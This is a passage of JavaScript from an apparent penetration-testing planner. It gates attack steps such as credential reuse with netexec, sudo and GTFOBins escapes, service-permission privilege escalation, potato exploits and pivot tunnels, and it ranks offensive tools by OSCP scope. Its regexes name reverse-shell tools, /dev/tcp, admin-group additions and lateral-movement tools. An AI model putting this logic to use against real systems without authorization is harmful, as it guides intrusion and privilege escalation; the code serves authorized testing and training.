      var hasNt = boundCred ? !!boundCred.nthash : availVals.some(function (v) { return !!(v && (v.nthash || v.hash)); });
      if (boundCred || availVals.length > 0) {
        if (runStr.indexOf('{{nthash}}') >= 0 && runStr.indexOf('{{password}}') < 0 && !hasNt) return false;
        if (runStr.indexOf('{{password}}') >= 0 && runStr.indexOf('{{nthash}}') < 0 && !hasPw) return false;
        if (/\b(?:nxc|netexec|crackmapexec|cme)\s+(?:ssh|ftp)\b/i.test(runStr) && !hasPw) return false;
      }
      if (/\b(?:nxc|netexec|crackmapexec|cme)\s+wmi\b/i.test(runStr)) {
        var vcOpenP = (root.OBOL && root.OBOL.command && root.OBOL.command.openPorts) ? root.OBOL.command.openPorts(facts) : [];
        if (facts.has('port:445') || facts.has('port:139') || vcOpenP.indexOf(445) >= 0 || vcOpenP.indexOf(139) >= 0) return false;
      }
      if (/\b(?:nxc|netexec|crackmapexec|cme)\s+ldap\b/i.test(runStr)) {
        var vcOpenLdap = (root.OBOL && root.OBOL.command && root.OBOL.command.openPorts) ? root.OBOL.command.openPorts(facts) : [];
        if (facts.has('port:445') || facts.has('port:139') || vcOpenLdap.indexOf(445) >= 0 || vcOpenLdap.indexOf(139) >= 0) {
          var ldapCredEq = vcCredEquiv(boundCred || null, facts);
          var ldapHostMeta = vcHostMeta(facts);
          if (ldapCredEq.uBare && vcDomainAuthConclusive(ldapCredEq, facts, ldapHostMeta)) {
            return false;
          }
        }
      }
    }
    if (action && action.id === 'flag-hunt-root-windows' && runStr.indexOf('{{dahash}}') >= 0) {
      var hasAdminHashCheck = facts.has('loot.ntds') || (facts.values && (facts.values('credential.available') || []).some(function (v) {
        return v && (v.nthash || v.hash) && (v.method === 'dcsync' || /^administrator$/i.test(String(v.user || v.username || '')));
      }));
      if (!hasAdminHashCheck) return false;
    }
    if (cmd.method === 'switched_sudo') {
      var swElig = analyzeSudoSwitchState(facts);
      if (!swElig.sudoUser) return false;
      if (!swElig.needsSwitch && !swElig.switchedViaSu) return false;
    }
    if (action && action.id === 'linux-user-switch' && commandLocus(cmd) === 'remote') {
      var rcLus = facts._resolvedContext;
      var lusTgt = (rcLus && rcLus.target) || (facts.context && facts.context.target) || '';
      var lusScope = lusTgt ? ('host:' + lusTgt) : '';
      var allLusFacts = (rcLus && Array.isArray(rcLus.allScopedFacts)) ? rcLus.allScopedFacts : [];
      var hasSshValFn = function (v) {
        return v && /^(?:ssh|sshpass)$/i.test(String(v.tool || v.via || v.method || v.shell || ''));
      };
      var hasSshFoot = facts.has('ssh.authenticated')
        || (facts.values && ((facts.values('foothold.linux') || []).some(hasSshValFn) || (facts.values('access.shell') || []).some(hasSshValFn)))
        || allLusFacts.some(function (f) {
          if (!f || f.state === 'refuted') return false;
          if (lusScope && f.scope && f.scope.indexOf('host:') === 0 && f.scope !== 'host:target' && f.scope !== lusScope) return false;
          if (f.kind === 'ssh.authenticated') return true;
          return (f.kind === 'foothold.linux' || f.kind === 'access.shell') && hasSshValFn(f.value);
        });
      if (!hasSshFoot) return false;
      var lusCred = rcLus && rcLus.credential;
      var sshAuthVals = (facts.values && facts.values('ssh.authenticated')) || [];
      if (!sshAuthVals.length && allLusFacts.length) {
        sshAuthVals = allLusFacts.filter(function (f) {
          return f && f.state !== 'refuted' && f.kind === 'ssh.authenticated'
            && (!lusScope || !f.scope || f.scope === 'host:target' || f.scope === lusScope);
        }).map(function (f) { return f.value; });
      }
      var sshKeyOnly = sshAuthVals.length > 0 && sshAuthVals.every(function (sv) {
        return sv && /key|id_rsa|ed25519|pubkey/i.test(String(sv.method || sv.via || sv.auth_method || '')) && !sv.password;
      });
      if (runStr.indexOf('{{ssh_key_path}}') >= 0) {
        var hasSshKeyVal = facts.has('loot.ssh_key') || facts.has('credential.ssh_key')
          || !!(rcLus && rcLus.params && rcLus.params.ssh_key_path)
          || sshKeyOnly;
        if (!hasSshKeyVal) return false;
      } else if (runStr.indexOf('{{password}}') >= 0) {
        if (sshKeyOnly || (lusCred && !lusCred.password)) return false;
        if (sshAuthVals.length > 0 && lusCred && lusCred.user) {
          var lusU = String(lusCred.user).toLowerCase();
          var matchesSshUser = sshAuthVals.some(function (sv) {
            var su = String((sv && (sv.user || sv.username || sv.identity)) || '').toLowerCase();
            return !su || su === lusU;
          });
          if (!matchesSshUser) return false;
        }
      }
    }

    if (runStr.indexOf('{{all_web_origins}}') >= 0 && root.OBOL && root.OBOL.command && root.OBOL.command.webOrigins) {
      var rcAllWeb = facts && facts._resolvedContext;
      var woTgt = (rcAllWeb && rcAllWeb.target) || (facts.context && facts.context.target) || '';
      var woEng = (rcAllWeb && rcAllWeb.engagement) || (root.OBOL.store && root.OBOL.store.active ? root.OBOL.store.active() : null);
      var woCheck = root.OBOL.command.webOrigins(facts, { target: woTgt, engagement: woEng });
      if (!woCheck || !Array.isArray(woCheck.all) || woCheck.all.length < 2) return false;
    }

    if (action && action.id === 'weak-service-permissions' && (/\bsc(?:\.exe)?\s+config\b/i.test(runStr) || cmd.method === 'binary-replace' || cmd.method === 'binary-replace-admin')) {
      if (facts.has('privesc.writable_service_binary') && !facts.has('privesc.modifiable_service_dacl') && /\bsc(?:\.exe)?\s+config\b/i.test(runStr)) {
        return false;
      }
      if (facts.has('privesc.modifiable_service_registry') && !facts.has('privesc.modifiable_service_dacl') && !facts.has('privesc.writable_service_binary')) {
        return false;
      }
    }
    if (action && action.id === 'web-login-brute') {
      if (/\bwpscan\b/i.test(runStr)) {
        var wpCues = (typeof facts.values === 'function')
          ? (facts.values('web.cms') || []).concat(facts.values('web.tech') || [], facts.values('web.paths') || [], facts.values('web.content_map') || [])
          : [];
        var hasWpCue = wpCues.some(function (v) { return v && /wordpress|wp-login|wp-content|wp-admin/i.test(typeof v === 'string' ? v : JSON.stringify(v)); });
        if (!hasWpCue) return false;
      } else if (/http-post-form/i.test(runStr)) {
        var hasWebLoginForm = facts.has('web.login_form') || facts.has('web.forms_discovered') || facts.has('web.endpoint_param');
        if (!hasWebLoginForm) return false;
      }
    }
    if (action && (action.id === 'postgres-login' || action.id === 'postgres-rce' || action.id === 'mysql-login' || action.id === 'mysql-loot' || action.id === 'mysql-outfile-rce')
        && commandLocus(cmd) === 'remote' && /{{target}}/.test(runStr)) {
      var chkDbPort = (action.id === 'postgres-login' || action.id === 'postgres-rce') ? 5432 : 3306;
      var hasExtDbPort = facts.has('port:' + chkDbPort) || facts.has('service.' + (chkDbPort === 5432 ? 'postgresql' : 'mysql'));
      if (!hasExtDbPort && facts.has('scan.local.listeners')) {
        var hasDbForward = facts.has('pivot.ports') || facts.has('tunnel.socks') || facts.has('tunnel.route') || facts.has('pivot.active');
        if (!hasDbForward) return false;
      }
    }
    if (action && action.id === 'pivot-reach-listener') {
      var pIsWin = facts.has('foothold.windows') || facts.has('os.windows');
      var pIsLin = facts.has('foothold.linux') || facts.has('os.linux');
      if (pIsWin && !pIsLin && ((cmd.locus === 'onhost' && cmd.tool === 'sh') || /(?:^|\s)\.\/chisel\b|\/dev\/tcp\/127\.0\.0\.1/i.test(runStr) || cmd.method === 'ssh-portfwd')) {
        if (cmd.method !== 'ssh-portfwd' || (!facts.has('port:22') && !facts.has('ssh.reachable') && !facts.has('ssh.authenticated'))) {
          return false;
        }
      }
      if (pIsLin && !pIsWin && /chisel\.exe\b|\bpowershell\b|\bInvoke-WebRequest\b/i.test(runStr)) {
        return false;
      }
    }
    if (action && action.id === 'sudo-third-party-automation' && cmd.method && cmd.method !== 'audit-sudo' && facts && typeof facts.values === 'function') {
      var tpVals = facts.values('privesc.sudo_third_party') || [];
      if (tpVals.length) {
        var tpAllowed = {};
        tpVals.forEach(function (v) {
          if (!v) return;
          if (v.bin) tpAllowed[String(v.bin).toLowerCase()] = 1;
          if (Array.isArray(v.bins)) v.bins.forEach(function (b) { if (b) tpAllowed[String(b).toLowerCase()] = 1; });
        });
        if (Object.keys(tpAllowed).length && !tpAllowed[String(cmd.method).toLowerCase()]) {
          return false;
        }
      }
    }

    if (root.OBOL && root.OBOL.command && typeof root.OBOL.command.isWindowsOpenSsh === 'function') {
      var rcWsh = facts && facts._resolvedContext;
      var wshTgt = (rcWsh && rcWsh.target) || (facts.context && facts.context.target) || '';
      if ((!action || action.id !== 'windows-custom-binary-triage')
        && (cmd.tool === 'ssh' || cmd.tool === 'sh' || cmd.tool === 'ligolo-agent' || /\b(?:ssh|scp|nxc\s+ssh|netexec\s+ssh)\b/i.test(runStr))
        && root.OBOL.command.isWindowsOpenSsh(facts, wshTgt)
        && /(?:chmod\s+\+x|\/tmp\/agent\b|2>\/dev\/null|\/etc\/hosts\b|\bip\s+-4\s+addr\b)/i.test(runStr)) {
        return false;
      }
    }

    if (action && action.id === 'sudo-abuse' && facts && typeof facts.values === 'function') {
      var srValsEl = facts.values('privesc.sudo_rights') || [];
      var sbValsEl = facts.values('privesc.sudo_binary') || [];
      var hasSudoAllOrShell = srValsEl.some(function (v) {
        return v && Array.isArray(v.entries) && v.entries.some(function (e) {
          var ep = String(e || '').replace(/^\s*(?:[a-z_][a-z0-9_.-]*\s+\S+\s*=\s*)?\([^)\r\n]*\)\s*(?:(?:NOPASSWD|PASSWD|SETENV|NOSETENV|EXEC|NOEXEC|LOG_INPUT|LOG_OUTPUT)\s*:\s*)*/i, '').trim();
          return /\bALL\s*$/i.test(ep) || /\/(?:ba|da|z|k)?sh\b/i.test(ep);
        });
      }) || sbValsEl.some(function (b) { return b && /^(?:sh|bash|zsh|dash|ksh|su|sudo)$/.test(String(b.bin || b.binary || '').toLowerCase()); });
      var hasSudoPagerBin = sbValsEl.some(function (b) { return b && /^(?:systemctl|journalctl|less|more|man)$/.test(String(b.bin || b.binary || '').toLowerCase()); });
      var hasSudoNonPagerBin = sbValsEl.some(function (b) { return b && !/^(?:systemctl|journalctl|less|more|man)$/.test(String(b.bin || b.binary || '').toLowerCase()); });
      if (/sudo\s+su\s+-/i.test(runStr) && srValsEl.length > 0 && (sbValsEl.length > 0 || srValsEl.some(function (v) { return v && Array.isArray(v.entries) && v.entries.length > 0; })) && !hasSudoAllOrShell) {
        return false;
      }
      if (cmd.method === 'pager-escape' && sbValsEl.length > 0 && !hasSudoPagerBin) {
        return false;
      }
      if (cmd.method === 'gtfobins-perm' && (!sbValsEl.length || (hasSudoPagerBin && !hasSudoNonPagerBin))) {
        return false;
      }
      if (/\bsystemctl\s+status\b/i.test(runStr) && sbValsEl.length > 0 && !hasSudoPagerBin) {
        return false;
      }
      if (/sudo\s+\{\{binary\}\}\s+-c\b/i.test(runStr) && sbValsEl.length > 0 && !sbValsEl.some(function (b) {
        return b && /^(?:vi|vim|rvim|rview|view|ex|vimdiff|python|python2|python3|perl|ruby|php|lua|node|expect|bash|sh|zsh|dash|ksh)$/.test(String(b.bin || b.binary || '').toLowerCase());
      })) {
        return false;
      }
    }
    if (action && action.id === 'doas-abuse' && cmd.method === 'doas-plugin' && facts && typeof facts.values === 'function') {
      var doasPluginMatch = (facts.values('privesc.doas') || []).some(function (dv) {
        return dv && dv.cmd && /(?:^|\/)dstat$/i.test(String(dv.cmd).trim());
      });
      if (!doasPluginMatch) return false;
    }
    if (action && action.id === 'keepass-dump-recover' && facts && typeof facts.values === 'function') {
      var kpPool = (facts.values('loot.keepass_dump') || []).concat(facts.values('loot.files') || []);
      var kpPaths = [];
      kpPool.forEach(function (kv) {
        if (!kv) return;
        if (kv.file) kpPaths.push(String(kv.file));
        if (kv.path) kpPaths.push(String(kv.path));
        if (Array.isArray(kv.files)) kv.files.forEach(function (kf) { if (kf) kpPaths.push(String(kf)); });
      });
      var hasKpDmp = kpPaths.some(function (p) { return /\.dmp$/i.test(p); });
      var hasKpKdbx = kpPaths.some(function (p) { return /\.kdbx?$/i.test(p); });
      if (hasKpKdbx && !hasKpDmp && /keepass_dump_masterkey\.py/i.test(runStr)) return false;
      if (cmd.method === 'kdbx-crack' && cmd.method_step === 1 && hasKpKdbx && !kpPaths.some(function (p) { return /[\\/]/.test(p); })) {
        return false;
      }
    }
    if (action && action.id === 'systemd-timer-abuse' && facts && typeof facts.has === 'function') {
      if (facts.has('privesc.writable_systemd_unit') && !facts.has('privesc.cron_writable')) {
        var sysUnitVals = (facts.values('privesc.writable_systemd_unit') || []).concat(facts.values('privesc.systemd_timer') || []);
        var hasTimerScriptPath = sysUnitVals.some(function (v) { return v && v.script_path && !/\.(?:service|timer)$/i.test(String(v.script_path)); });
        if (!hasTimerScriptPath && />>\s*["']?\{\{unit_path\}\}["']?/i.test(runStr)) {
          return false;
        }
      }
    }
    if (action && action.id === 'windows-custom-binary-triage' && Array.isArray(cmd.when_all)) {
      if (cmd.when_all.some(function (wk) { return !facts || !facts.has || !facts.has(wk); })) return false;
    }
    if (action && action.id === 'flag-hunt-root-linux' && cmd.method === 'suid-shell-entry') {
      return needsInteractiveRootEntry(facts);
    }

    return true;
  }

  function parseIpv4Octets(ip) {
    var m = /^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/.exec(String(ip || '').trim());
    if (!m) return null;
    var a = +m[1], b = +m[2], c = +m[3], d = +m[4];
    if (a > 255 || b > 255 || c > 255 || d > 255) return null;
    return [a, b, c, d];
  }

  function ipToUint32(oct) {
    return (((oct[0] << 24) >>> 0) + (oct[1] << 16) + (oct[2] << 8) + oct[3]) >>> 0;
  }

  function ipInCidrPrefix(ip, cidrStr) {
    var ipOct = parseIpv4Octets(ip);
    if (!ipOct || !cidrStr) return false;
    var m = /^(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})(?:\/(\d{1,2}))?$/.exec(String(cidrStr).trim());
    if (!m) return false;
    var netOct = parseIpv4Octets(m[1]);
    if (!netOct) return false;
    var pfx = m[2] != null ? parseInt(m[2], 10) : 24;
    if (isNaN(pfx) || pfx < 1 || pfx > 32) return false;
    var mask = pfx === 32 ? 0xFFFFFFFF : ((0xFFFFFFFF << (32 - pfx)) >>> 0);
    return (ipToUint32(ipOct) & mask) === (ipToUint32(netOct) & mask);
  }

  function isRfc1918PivotCandidateIp(ip) {
    var oct = parseIpv4Octets(ip);
    if (!oct) return false;
    return oct[0] === 10 || (oct[0] === 172 && oct[1] >= 16 && oct[1] <= 31);
  }

  function isUnreachedPivotHost(eng, ip) {
    if (!eng || !ip) return false;
    var ipStr = String(ip).trim();
    var scope = 'host:' + ipStr;
    var factsArr = Array.isArray(eng.facts) ? eng.facts : [];
    var hasOpenPort = factsArr.some(function (f) {
      return f && f.state !== 'refuted' && f.scope === scope && /^port:\d+$/.test(String(f.kind || ''));
    });
    if (hasOpenPort) return false;
    if (isPivotRoutedTarget(null, eng, ipStr)) return false;
    var ipOct = parseIpv4Octets(ipStr);
    if (!ipOct) return false;
    var ipPfx16 = ipOct[0] + '.' + ipOct[1];
    var tgts = (eng.targets || []).filter(function (t) { return t && (t.ip || t.id); });
    if (tgts.length < 2) return false;
    var pfxCounts = {}, pfxWithPorts = {}, pfxWithBriefingCred = {}, distinct = [];
    tgts.forEach(function (t) {
      var tip = String(t.ip || t.id || '').trim();
      var tOct = parseIpv4Octets(tip);
      if (!tOct) return;
      var p16 = tOct[0] + '.' + tOct[1];
      if (!pfxCounts[p16]) distinct.push(p16);
      pfxCounts[p16] = (pfxCounts[p16] || 0) + 1;
      var tScope = 'host:' + tip;
      if (factsArr.some(function (f) { return f && f.state !== 'refuted' && f.scope === tScope && /^port:\d+$/.test(String(f.kind || '')); })) {
        pfxWithPorts[p16] = true;
      }
    });
    if (distinct.length < 2) return false;
    var extPfxs = {};
    if (Object.keys(pfxWithPorts).length > 0) {
      extPfxs = pfxWithPorts;
    } else {
      var p = eng.params || {};
      var lhOct = parseIpv4Octets(p.lhost);
      var lhostP16 = lhOct ? (lhOct[0] + '.' + lhOct[1]) : '';
      if (lhostP16 && pfxCounts[lhostP16]) {
        extPfxs[lhostP16] = true;
      } else {
        factsArr.forEach(function (f) {
          if (!f || f.state !== 'supported' || f.kind !== 'credential.available') return;
          var v = f.value || {};
          var fh = String(v.forHost || v.originHost || (/^host:/.test(f.scope || '') && f.scope !== 'host:target' ? f.scope.slice(5) : '') || '').trim();
          var fhOct = parseIpv4Octets(fh);
          var fp16 = fhOct ? (fhOct[0] + '.' + fhOct[1]) : '';
          if (fp16 && pfxCounts[fp16]) pfxWithBriefingCred[fp16] = true;
        });
        if (Object.keys(pfxWithBriefingCred).length > 0) {
          extPfxs = pfxWithBriefingCred;
        } else {
          var ptOct = parseIpv4Octets(p.target);
          var paramTgtP16 = ptOct ? (ptOct[0] + '.' + ptOct[1]) : '';
          if (paramTgtP16 && pfxCounts[paramTgtP16]) {
            extPfxs[paramTgtP16] = true;
          } else {
            var bestP16 = distinct[0], bestCnt = pfxCounts[bestP16] || 0;
            for (var di = 1; di < distinct.length; di++) {
              if ((pfxCounts[distinct[di]] || 0) > bestCnt) { bestP16 = distinct[di]; bestCnt = pfxCounts[bestP16]; }
            }
            extPfxs[bestP16] = true;
          }
        }
      }
    }
    return !extPfxs[ipPfx16];
  }

  function isPivotRoutedTarget(facts, eng, targetIp) {
    var ip = String(targetIp || (eng && eng.activeTarget) || (eng && eng.params && eng.params.target) || '').trim();
    function slash24Of(addr) {
      var o = parseIpv4Octets(addr);
      return o ? (o[0] + '.' + o[1] + '.' + o[2]) : '';
    }
    var ip24 = slash24Of(ip);
    var engFacts = (eng && Array.isArray(eng.facts)) ? eng.facts : ((facts && Array.isArray(facts.facts)) ? facts.facts : []);
    var hasActiveTunnel = false;
    var pivotHosts = {};
    var activeTunnelCidrs = [];
    var directScanHosts = [];
    for (var i = 0; i < engFacts.length; i++) {
      var f = engFacts[i];
      if (!f || f.state !== 'supported') continue;
      if ((f.kind === 'ports.open' || (f.kind === 'scan.nmap.quick' && (!f.value || f.value.noOpenPorts !== true)))
          && f.scope && f.scope.indexOf('host:') === 0 && !/proxychains/i.test(String(f.source || ''))) {
        var dsIp = f.scope.slice(5);
        if (dsIp && dsIp !== 'target' && directScanHosts.indexOf(dsIp) < 0) directScanHosts.push(dsIp);
      }
      if (f.kind !== 'tunnel.route' && f.kind !== 'tunnel.socks' && f.kind !== 'pivot.tunnel.active') continue;
      var v = f.value || {};
      var pivScopeIp = (f.scope && f.scope.indexOf('host:') === 0) ? f.scope.slice(5) : (v.pivot || v.pivotHost || '');
      if ((f.kind === 'tunnel.route' && v.via === 'ligolo') || (f.kind === 'pivot.tunnel.active' && v.type === 'ligolo')) {
        if (pivScopeIp && ligoloAwaitingKernelRoute(facts, eng, pivScopeIp)) continue;
      }
      if (f.kind === 'pivot.tunnel.active' && v.type && !/^(?:ligolo|chisel|ssh-dynamic|sshuttle)$/i.test(String(v.type))) continue;
      hasActiveTunnel = true;
      if (f.scope && f.scope.indexOf('host:') === 0) pivotHosts[f.scope.slice(5)] = true;
      if (v.pivot) pivotHosts[String(v.pivot)] = true;
      if (v.pivotHost) pivotHosts[String(v.pivotHost)] = true;
      var cands = [];
      if (v.subnet) cands.push(v.subnet);
      if (v.cidr) cands.push(v.cidr);
      if (v.route) cands.push(v.route);
      if (Array.isArray(v.subnets)) cands = cands.concat(v.subnets);
      if (Array.isArray(v.cidrs)) cands = cands.concat(v.cidrs);
      for (var ci = 0; ci < cands.length; ci++) {
        if (cands[ci] && activeTunnelCidrs.indexOf(cands[ci]) < 0) activeTunnelCidrs.push(cands[ci]);
        if (ip && ipInCidrPrefix(ip, cands[ci])) return true;
      }
    }
    var extPivot24s = {};
    Object.keys(pivotHosts).forEach(function (ph) {
      if (!activeTunnelCidrs.some(function (c) { return ipInCidrPrefix(ph, c); })) {
        var ph24 = slash24Of(ph);
        if (ph24) extPivot24s[ph24] = true;
      }
    });
    if (facts && typeof facts.has === 'function' && facts.has('tunnel.reachable_via_pivot')) {
      var rVals = typeof facts.values === 'function' ? (facts.values('tunnel.reachable_via_pivot') || []) : [];
      var activeReach = rVals.some(function (v) {
        if (!v || v.active === false) return false;
        if (v.tunnelKind && v.tunnelKind !== 'route' && v.tunnelKind !== 'socks') return false;
        if (v.via === 'ligolo' && v.pivotHost && ligoloAwaitingKernelRoute(facts, eng, v.pivotHost)) return false;
        if (ip24 && extPivot24s[ip24]) return false;
        if (ip24 && v.pivotHost && slash24Of(v.pivotHost) === ip24 && (!v.subnet || !ipInCidrPrefix(v.pivotHost, v.subnet))) return false;
        return true;
      });
      if (activeReach) return true;
    }
    if (ip24 && extPivot24s[ip24]) return false;
    if (hasActiveTunnel && ip && !pivotHosts[ip] && isRfc1918PivotCandidateIp(ip)) {
      var ipOct = parseIpv4Octets(ip);
      var ipSlash16 = ipOct ? (ipOct[0] + '.' + ipOct[1] + '.') : '';
      var initialTargets = (eng && Array.isArray(eng.targets)) ? eng.targets : [];
      var directPrefixes = { '192.168.': true };
      Object.keys(pivotHosts).forEach(function (ph) {
        var pOct = parseIpv4Octets(ph);
        if (pOct) directPrefixes[pOct[0] + '.' + pOct[1] + '.'] = true;
      });
      if (initialTargets.length && !initialTargets[0].pivot && !pivotHosts[initialTargets[0].ip || '']) {
        var t0Oct = parseIpv4Octets(initialTargets[0].ip || '');
        if (t0Oct) directPrefixes[t0Oct[0] + '.' + t0Oct[1] + '.'] = true;
      }
      if (ipSlash16 && !directPrefixes[ipSlash16]) return true;
    }
    return false;
  }

  function resolvePivotSubnet(factsOrArr, eng, targetIp, extraText) {
    var pool = [];
    if (Array.isArray(factsOrArr)) pool = pool.concat(factsOrArr);
    else if (factsOrArr && Array.isArray(factsOrArr.facts)) pool = pool.concat(factsOrArr.facts);
    if (eng && Array.isArray(eng.facts)) pool = pool.concat(eng.facts);
    var tgt = String(targetIp || (eng && eng.activeTarget) || (eng && eng.params && eng.params.target) || '').trim();
    var lhost = String((eng && eng.params && eng.params.lhost) || '').trim();
    var candidates = [];
    var kindPriority = { 'tunnel.route': 1, 'pivot.candidate_subnet': 2, 'network.subnet_candidate': 3, 'pivot.active': 4, 'pivot.tunnel.active': 5, 'pivot.subnet_discovered': 6, 'pivot.candidate': 7 };
    for (var i = 0; i < pool.length; i++) {
      var f = pool[i];
      if (!f || f.state !== 'supported' || !kindPriority[f.kind]) continue;
      var v = f.value || {};
      var arr = [];
      if (v.subnet) arr.push(v.subnet);
      if (v.cidr) arr.push(v.cidr);
      if (v.route) arr.push(v.route);
      if (Array.isArray(v.subnets)) arr = arr.concat(v.subnets);
      if (Array.isArray(v.cidrs)) arr = arr.concat(v.cidrs);
      for (var ai = 0; ai < arr.length; ai++) {
        var raw = String(arr[ai] || '').trim();
        if (/^\d{1,3}(?:\.\d{1,3}){3}\/\d{1,2}$/.test(raw)) {
          candidates.push({ cidr: raw, prio: kindPriority[f.kind] });
        }
      }
    }
    candidates.sort(function (a, b) { return a.prio - b.prio; });
    if (tgt) {
      for (var ci = 0; ci < candidates.length; ci++) {
        if (ipInCidrPrefix(tgt, candidates[ci].cidr)) return candidates[ci].cidr;
      }
    }
    if (candidates.length) return candidates[0].cidr;
    var ipBag = [];
    if (tgt) ipBag.push(tgt);
    var targets = (eng && Array.isArray(eng.targets)) ? eng.targets : [];
    for (var ti = 0; ti < targets.length; ti++) {
      if (targets[ti] && targets[ti].ip) ipBag.push(String(targets[ti].ip));
    }
    if (extraText) {
      var mIps = String(extraText).match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g);
      if (mIps) ipBag = ipBag.concat(mIps);
    }
    for (var bi = 0; bi < ipBag.length; bi++) {
      if (lhost && ipBag[bi] === lhost) continue;
      if (isRfc1918PivotCandidateIp(ipBag[bi])) {
        var oct = parseIpv4Octets(ipBag[bi]);
        if (oct) return oct[0] + '.' + oct[1] + '.' + oct[2] + '.0/24';
      }
    }
    return '10.10.10.0/24';
  }

  function needsPostPromotionAdminLogon(facts, eng, targetIp) {
    if (!facts || typeof facts.has !== 'function') return false;
    if (!facts.has('access.admin') || facts.has('objective.root_flag')) return false;
    var acts = (eng && Array.isArray(eng.activities)) ? eng.activities : [];
    if (!acts.length) return false;
    var promoIdx = -1;
    for (var i = 0; i < acts.length; i++) {
      var act = acts[i];
      if (!act) continue;
      var actTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
      if (targetIp && actTgt && actTgt !== targetIp) continue;
      var actCmd = String(act.command || '');
      var actOut = String(act.stdout || act.output || act.sample || '');
      var combo = actCmd + '\n' + actOut;
      var unwrappedCombo = combo.replace(/\r?\n\s*/g, '');
      if (/\b(?:net\s*localgroup\s*administrators[^\r\n]*\/add|Add-LocalGroupMember[^\r\n]*Administrators)\b/i.test(unwrappedCombo)
        || /Alias\s+name\s+administrators\b[\s\S]*?\bMembers\b[\s\S]*?The command completed successfully/i.test(actOut)) {
        if (act.outcome && (act.outcome.kind === 'environment-error' || act.outcome.kind === 'rejected' || act.outcome.kind === 'authorization-denied' || act.outcome.kind === 'completed-negative' || (act.outcome.signals && act.outcome.signals.negative))) {
          continue;
        }
        if (root.OBOL && root.OBOL._parserCommon && typeof root.OBOL._parserCommon._has_win_admin_stage_failure === 'function'
            && root.OBOL._parserCommon._has_win_admin_stage_failure(actOut, actCmd, '')) {
          continue;
        }
        if (/C:\\Windows\\system32>\s*$/i.test(actOut.trim())) {
          return false;
        }
        promoIdx = i;
        break;
      }
    }
    if (promoIdx < 0) return false;

    for (var j = 0; j < promoIdx; j++) {
      var newerAct = acts[j];
      if (!newerAct) continue;
      var nTgt = newerAct.target || (/^host:/.test(newerAct.scope || '') ? newerAct.scope.slice(5) : '');
      if (targetIp && nTgt && nTgt !== targetIp) continue;
      var newerCmd = String(newerAct.command || '');
      var newerOut = String(newerAct.stdout || newerAct.output || newerAct.sample || '');
      if (/\b(?:evil-winrm|impacket-(?:psexec|wmiexec|smbexec|atexec)|psexec\.py|wmiexec\.py|smbexec\.py|xfreerdp|nxc\s+winrm)\b/i.test(newerCmd) || /\*Evil-WinRM\*\s+PS\b|C:\\Windows\\system32>/i.test(newerOut)) {
        return false;
      }
    }

    return true;
  }

  function potatoFamilyOf(s) {
    var m = /(PrintSpoofer|GodPotato|JuicyPotato|SigmaPotato|SweetPotato|RoguePotato)/i.exec(String(s || ''));
    return m ? m[1].toLowerCase() : '';
  }

  function analyzePotatoFailures(eng, targetIp, facts) {
    var failedFams = Object.create(null);
    var hasUnverifiedCb = false;
    var hasSysOrAdm = !!(facts && typeof facts.has === 'function' && (facts.has('access.system') || facts.has('access.admin')));
    ((eng && eng.activities) || []).forEach(function (act) {
      if (!act) return;
      if (targetIp && act.target && act.target !== targetIp) return;
      var aCmdPot = String(act.command || act.dispatch || '');
      var aOutPot = String(act.output || act.stdout || '');
      var blk = act.blockers || [];
      var isPotFail = blk.indexOf('blocker.potato') >= 0
        || (act.outcome && /Operation failed or timed out|CoGetInstanceFromIStorage|CreateProcess\w*(?:\(\))?\s*failed/i.test(aOutPot));
      if (isPotFail) {
        var pf = potatoFamilyOf(aCmdPot);
        if (pf) failedFams[pf] = 1;
      }
      if (!hasSysOrAdm && ((/\[\*\]\s*process\s+start\s+with\s+pid\s+\d+/i.test(aOutPot)
          && /(?:-e\s+[A-Za-z0-9+/=]{16,}|--revshell\b|\bnc(?:at|64)?(?:\.exe)?\b|listening on \[any\])/i.test(aCmdPot + '\n' + aOutPot))
          || (/(?:\[New Reverse Shell\]|\bSession\s+ID\s*[<[]?\d+[>\]]?|\bInteracting with session\b)/i.test(aOutPot)
            && !/\bnt authority\\system\b/i.test(aOutPot)
            && (/\|\s*N\/A\s*\||WINDOWS\s+\?\?\?/i.test(aOutPot) || /(?:^|[>\r\n])whoami[ \t]*\r?\n(?:whoami[ \t]*\r?\n)?(?:[ \t]*\r?\n)*(?:[A-Za-z]:\\[^>]*>[ \t]*|\^C|\[!\])/im.test(aOutPot)))
          || (act.outcome && /Detached elevated process launched|whoami \/ user probe returned blank/i.test(String(act.outcome.title || ''))))) {
        hasUnverifiedCb = true;
      }
    });
    return { failedFams: failedFams, hasUnverifiedCb: hasUnverifiedCb };
  }

  // The default command index for a move at a given locus: among commands matching the locus, not yet
  // settled, and not skipped (skipFn lets the UI exclude commands gated on facts the operator has not
  // earned yet), prefer the house toolkit (nxc), then a switchless probe, then earliest pack order. Falls
  // back to the first locus-matching command (even if settled/gated) so the toggle always has a target.
  function preferredCommandIndex(move, locus, facts, skipFn, triedFn) {
    if (OBOL.pack && OBOL.pack._cloudPreferredCommandIndex) {
      return OBOL.pack._cloudPreferredCommandIndex(move, locus, facts, skipFn, triedFn);
    }
    return 0;
  }
  function moveToolkitRank(move) {
    var cs = (move && move.commands) || [];
    for (var i = 0; i < cs.length; i++) if (commandToolkitRank(cs[i]) === 0) return 0;
    return 1;
  }

  // scope - where a technique sits in the OSCP syllabus, for a newcomer-safe lens:
  //   'oscp' core exam material · 'oscp+' modern AD past the core · 'beyond' exotic / legacy / edge CVEs.
  // Default is 'oscp'; a move escalates only when its id, tool, or an earned gate fact matches a curated
  // signal. Curated (not auto-derived) because syllabus placement is a judgment call, overridable via d.scope.
  var SCOPE_BEYOND_IDS = { 'nopac': 1, 'printnightmare': 1, 'ms14-068': 1, 'zerologon': 1, 'zerologon-exploit': 1 };
  var SCOPE_BEYOND_TOOLS = { 'zerologon-scan': 1, sharpwsus: 1, sharpsccm: 1, sccmhunter: 1 };
  var SCOPE_BEYOND_FACTS = { 'ad.zerologon': 1, 'ad.sid_history': 1 };
  var SCOPE_PLUS_TOOLS = { certipy: 1, pywhisker: 1, ntlmrelayx: 1, responder: 1, coercer: 1, mitm6: 1,
    'impacket-ticketer': 1, 'impacket-rbcd': 1, 'impacket-getst': 1,
    'petitpotam.py': 1, 'printerbug.py': 1, 'dfscoerce.py': 1, targetedkerberoast: 1 };
  // Note: credential.certificate is deliberately NOT a plus-fact - it is overloaded (an ADCS cert in AD,
